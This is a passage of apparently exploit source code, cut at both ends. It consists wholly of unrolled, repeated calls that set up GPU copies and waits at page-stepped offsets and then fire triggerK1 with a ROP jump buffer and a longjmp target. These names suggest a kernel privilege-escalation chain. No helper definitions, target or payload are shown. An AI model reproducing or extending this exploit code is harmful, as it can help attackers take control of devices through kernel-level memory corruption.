    p12_setup_gpu_copy(p12v_va + 0x194000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x198000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x19c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1a0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1a4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1a8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1ac000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1b0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1b4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1b8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1bc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1c0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1c4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1c8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1cc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1d0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1d4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1d8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1dc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1e0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1e4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1e8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1ec000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1f0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1f4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1f8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12v_va + 0x1fc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x0, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x10000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x14000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x18000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x20000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x24000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x28000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x2c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x30000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x34000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x38000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x3c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x40000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x44000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x48000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x4c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x50000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x54000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x58000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x5c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x60000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x64000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x68000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x6c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x70000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x74000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x78000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x7c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x80000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x84000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x88000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x8c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x90000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x94000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x98000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x9c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xa0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xa4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xa8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xac000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xb0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xb4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xb8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xbc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xc0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xc4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xc8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xcc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xd0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xd4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xd8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xdc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xe0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xe4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xe8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xec000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xf0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xf4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xf8000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0xfc000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x100000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x104000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x108000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x10c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x110000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x114000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x118000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x11c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x120000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x124000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x128000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x12c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x130000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x134000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x138000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x13c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x140000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x144000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x148000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x14c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x150000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x154000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x158000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x15c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x160000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x164000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x168000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x16c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x170000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x174000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x178000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x17c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x180000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x184000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x188000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x18c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x190000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x194000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x198000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x19c000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1a0000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    p12_setup_gpu_copy(p12fdV2_va + 0x1a4000, 8); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
